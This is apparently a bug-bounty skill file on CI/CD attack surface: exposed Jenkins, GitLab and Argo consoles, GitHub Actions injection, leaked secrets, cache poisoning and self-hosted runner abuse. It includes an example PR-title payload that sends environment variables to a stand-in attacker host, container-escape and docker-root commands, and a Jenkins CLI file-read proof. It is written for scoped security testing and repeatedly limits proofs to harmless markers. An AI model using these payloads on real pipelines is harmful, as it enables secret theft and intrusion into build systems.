---
name: ci_cd_pipelines
description: "CI/CD attack surface — exposed Jenkins/GitLab/Argo consoles, GitHub Actions injection and pull_request_target, secrets in build logs and artifacts, cache poisoning, and self-hosted runner abuse"
---

# CI/CD Pipelines

Build systems hold the keys to production: cloud credentials, signing keys,
registry tokens, deploy SSH keys. Two ways in for a bug hunter: **exposed CI
infrastructure** (consoles, logs, artifacts) and **pipeline injection** through
inputs the pipeline trusts (PR titles, branch names, issue comments, forked code).

## Attack surface

| Surface | Where |
|---|---|
| Jenkins | `jenkins.`, `ci.`, `build.` hosts; `/script` (Groovy console), `/manage`, `/asynchPeople/`, `/job/*/lastBuild/consoleText`, `/whoAmI` |
| GitLab | `/explore`, public project pipelines `/-/pipelines`, job logs, artifacts, `/-/ci/lint`, runners |
| GitHub Actions | `.github/workflows/*.yml` in the org's public repos, run logs, artifacts, caches |
| Others | Travis/CircleCI public logs, TeamCity (`/guestAuth/`), Argo CD (`/api/v1/applications`), Drone, Buildkite, Bamboo, Spinnaker, Tekton dashboards |
| Artifact/registry | Artifactory/Nexus anonymous access, container registries, npm/PyPI org packages (`npx_confusion`) |

Find hosts with `subfinder`/`httpx` and the `search_dorks` queries; find workflows by
cloning the org's public repos.

## Detection — exposed infrastructure

| Probe | Vulnerable signal |
|---|---|
| `GET /script` on Jenkins (anonymous) | Groovy console loads — anonymous RCE (critical; prove with `println "id".execute().text` only if the program allows, otherwise stop at the page) |
| `GET /api/json?tree=jobs[name]`, `/asynchPeople/` or `/manage/asynchPeople/`, `/computer/api/json` | anonymous read: job names, users, agents |
| `X-Jenkins` header ≤ 2.441 or LTS ≤ 2.426.2 | CVE-2024-23897: CLI `@file` argument reads files (first lines without Overall/Read). Proof: `java -jar jenkins-cli.jar -s https://t/ -http help "@/etc/hostname"` (jar from `/jnlpJars/jenkins-cli.jar`, fetched from the target: ask before running it, or send the CLI request yourself) |
| `/job/<name>/lastBuild/consoleText`, `/job/<name>/ws/` | logs/workspace with secrets |
| Jenkins `/signup` | self-registration enabled → authenticated read (and often build) |
| TeamCity `/guestAuth/app/rest/builds`, Argo CD `/api/v1/applications` without token | anonymous project/app data, sometimes secrets |
| GitLab public project job logs and artifacts | `printenv`, `set -x` traces, `.env` files, kubeconfigs |
| Travis/CircleCI public logs for the org's repos | tokens printed in logs |

Scan logs and artifacts you download with `trufflehog filesystem <dir> --no-verification`
(verification sends each found secret to its provider), then validate only what
the program allows with `secret_validation`.

## Detection — GitHub Actions injection

Read every workflow in the org's public repos. Defaults changed in 2026:
`actions/checkout` v7 (backported to older majors on 20 July) refuses to check out
fork PR code in `pull_request_target` and PR-triggered `workflow_run` unless
`allow-unsafe-pr-checkout` is set, and GitHub adds a default policy that can block
`pull_request_target` on public repos. So a "pwn request" needs the opt-out, a
manual `git fetch`/`gh pr checkout` in a `run:` step, an SHA-pinned old checkout,
or another trigger such as `issue_comment`. Check recent run logs before claiming it.

| Pattern in the workflow | Why it's dangerous | Proof |
|---|---|---|
| `on: pull_request_target` (or `workflow_run`) **and** `actions/checkout` with `ref: ${{ github.event.pull_request.head.sha }}` then `run:` / build steps | runs fork PR code with the base repo's secrets and write token ("pwn request") | not something to prove on their repo — see below |
| `run:` lines interpolating `${{ github.event.issue.title }}`, `.body`, `.pull_request.title`, `.head_ref`, `.comment.body`, `.review.body`, `github.event.pages.*.page_name`, commit messages | shell injection: a PR title like `"; curl attacker.tld/$(env|base64 -w0) #` runs in the job | |
| `issue_comment` triggers that run commands from comments without an author-association check | any user triggers privileged runs | |
| A privileged job that checks out untrusted code and then only runs *its own* commands: `make`, `npm ci`, `pip install .`, `pytest`, `gradle`, `pre-commit`, a linter | the workflow looks clean, but the attacker's branch supplies what those commands run: `Makefile`, `package.json` scripts and `.npmrc`, `setup.py`, `conftest.py`, `build.gradle`, `.pre-commit-config.yaml`, `Dangerfile`, `jest`/`eslint` config, a local `uses: ./action`. Same on GitLab, Buildkite, Jenkins and CircleCI | name the command, the file it reads and who may change that file; prove it in your own copy of the pipeline |
| Self-hosted runners (`runs-on: self-hosted`) on public repos | fork PRs execute on the company's machine/network, and what a job leaves behind meets the next one unless runners are thrown away | |
| `actions/cache` keys shared between untrusted and release workflows | cache poisoning into release builds | |
| Job container options accepted from workflow files (`container.options`, services options) on Gitea/act runners | `--pid=host --ipc=host --cap-add=SYS_ADMIN --security-opt seccomp=unconfined` → `nsenter -t 1 -a` host root; "privileged: false" only forces the flag off (Gitea runner CVE-2026-73802, CVSS 9.9; act CVE-2026-58053) | `capsh --print`, `ps -ef` showing host processes |
| Runner user in the `docker` group | equals root: `docker run --privileged -v /:/host` defeats Harden-Runner `disable-sudo` (CVE-2025-32955) | `groups`, `ls -l /var/run/docker.sock` |
| Unanchored regex/webhook identity filters (CodeBuild `ACTOR_ID`) | eclipse the allowed actor with a longer, sequential GitHub user ID (GitHub App manifest flow can mint IDs) → build runs as trusted (Wiz CodeBreach) | |
| Third-party actions pinned by tag (`@v1`) rather than SHA | upstream compromise path (hardening, low) | |
| `permissions: write-all` or default write `GITHUB_TOKEN` | blast radius | |
| `echo "NAME=${{ github.event... }}" >> $GITHUB_ENV` (or `$GITHUB_OUTPUT`, `core.exportVariable`, `core.setOutput`) with attacker text | a newline in the value defines a second variable: `LD_PRELOAD`, `NODE_OPTIONS`, `BASH_ENV`, `PATH` → code execution in **later** steps, even ones that never touch the input; multi-line `<<EOF` delimiters can be closed early by text containing the delimiter (GitHub #1625652 `core.exportVariable` delimiter injection, $4,617) | |
| Untrusted text written to a file that a later step `source`s, `eval`s, or passes to `bash -c` / `node -e` | second-order injection | |
| Artifacts from a fork-triggered workflow downloaded and executed/extracted by a privileged `workflow_run` job | artifact poisoning: zip slip or a planted script in the trusted job | |

Static check of a cloned repo, then grep for what it can't judge. `zizmor` finds the risky
triggers, injections and cache or artifact mistakes in the table; it doesn't follow a `run:`
into the Makefile or script it calls, so do that yourself. Its unpinned-action and
permission warnings are hardening, not findings.

```bash
zizmor --offline --min-severity medium <repo>
rg -n 'pull_request_target|workflow_run|\$\{\{\s*github\.event\.(issue|pull_request|comment|review|head_commit|pages)' .github/workflows
rg -n 'GITHUB_ENV|GITHUB_OUTPUT|exportVariable|setOutput|download-artifact' .github/workflows
```

Proving injection without harming the org: most programs **do not** want you to
open malicious PRs against production repos. Report the vulnerable workflow with
the exact trigger, the injected expression, a payload that would only print a
marker (e.g. a PR title `a";echo MARKER;#`), and the secrets/permissions in
scope of that job. If the program explicitly allows it, open the PR from a fork
with a harmless marker and show the marker in the run log — never exfiltrate secrets.

## Real-world patterns

`search_reports(query="jenkins script console")`, `query="github actions"`, `query="travis ci log token"`:

- Snapchat #231460 — open production Jenkins; #258117 — RCE/LFI on a test Jenkins.
- DoD #768266, Ubiquiti #403402 — public Jenkins with `/script` enabled.
- Udemy #182104 — exposed Jenkins dashboard led to source disclosure.
- HackerOne #215625, Grammarly #496937, Tron #472651 — tokens and keys in Travis CI logs.
- GitLab #894569 — running pipeline jobs as an arbitrary user; #1439593 — file read via bulk-import pipeline.
- Linux Foundation #2410111 — Docker secret disclosure through GitHub Actions cache poisoning.
- GitHub #3527771 — label manipulation compromising Actions label checks.

## Proof standard

- Exposed consoles: the URL, unauthenticated request and response showing the console/data, and what it gives (job list with prod deploy jobs, credentials store, script console).
- Leaked secrets: the log/artifact URL and line, validated per `secret_validation`.
- Workflow injection: file path and line in the repo at a specific commit, the trigger an outsider controls, and the secrets/permissions reachable. Include a harmless marker PoC only when allowed.

## Anti-patterns

- Executing commands on an exposed Jenkins/Argo beyond a single harmless identity check, or modifying jobs.
- Opening PRs/issues with payloads on the org's repos without explicit permission.
- Reporting tag-pinned actions or missing `permissions:` blocks as high — they're hardening.
- Reporting logs that contain only masked secrets (`***`).

## Tells from disclosed reports
- **Dependency confusion** on npm, PyPI and RubyGems (PayPal $30k, Yelp, Basecamp): internal names from source maps, lockfiles or errors that are unclaimed publicly.
- **Build-cache poisoning** led to RCE and secret theft (Mozilla fxa, $8k). CI runners read or poisoned other projects' caches (GitLab $2k).
- **`pull_request_target` and untrusted PR code with secrets** in org repos. Delimiter injection in `core.exportVariable` (GitHub $4.6k).
- **Running pipelines as another user** (GitLab $12k) via mirror plus trigger tricks.
